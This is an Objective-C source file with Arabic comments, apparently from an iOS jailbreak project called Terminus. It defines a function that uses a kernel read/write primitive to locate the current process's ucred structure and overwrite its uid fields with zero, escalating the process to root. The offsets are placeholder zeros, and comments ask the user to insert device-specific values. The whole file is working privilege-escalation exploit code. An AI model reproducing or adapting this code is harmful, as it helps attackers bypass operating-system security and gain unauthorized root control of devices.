#import "terminus_credential.h"
#import "krw.h" // من مجلد Terminus/sources/krw/

// دوال مساعدة (يجب توفيرها من Demo في Terminus)
extern uint64_t current_proc_kaddr(void); 
extern BOOL krw_is_ready(void);

// ⚠️ عدّل هذه الإزاحات حسب جهازك (راجع device_profiles/*.json)
#define PROC_STRUCT_OFFSET_UCRED 0x0000000000000000 // <-- ضع الإزاحة الصحيحة هنا
#define UCRED_OFFSET_CR_UID      0x0000000000000000 // <-- ضع الإزاحة الصحيحة هنا

BOOL terminus_is_root(void) {
    return getuid() == 0;
}

BOOL terminus_elevate_to_root(void) {
    if (terminus_is_root()) return YES;
    if (!krw_is_ready()) return NO;

    uint64_t proc = current_proc_kaddr();
    if (!proc) return NO;

    // قراءة مؤشر ucred من proc
    uint64_t ucred = 0;
    if (krw_kreadbuf(proc + PROC_STRUCT_OFFSET_UCRED, &ucred, 8) != 0) return NO;
    if (!ucred) return NO;

    // كتابة 0 في حقول uid (cr_uid, cr_ruid, cr_svuid)
    uint32_t zero = 0;
    for (int i = 0; i < 3; i++) {
        if (krw_kwritebuf(ucred + UCRED_OFFSET_CR_UID + (i * 4), &zero, 4) != 0) return NO;
    }

    return terminus_is_root();
}
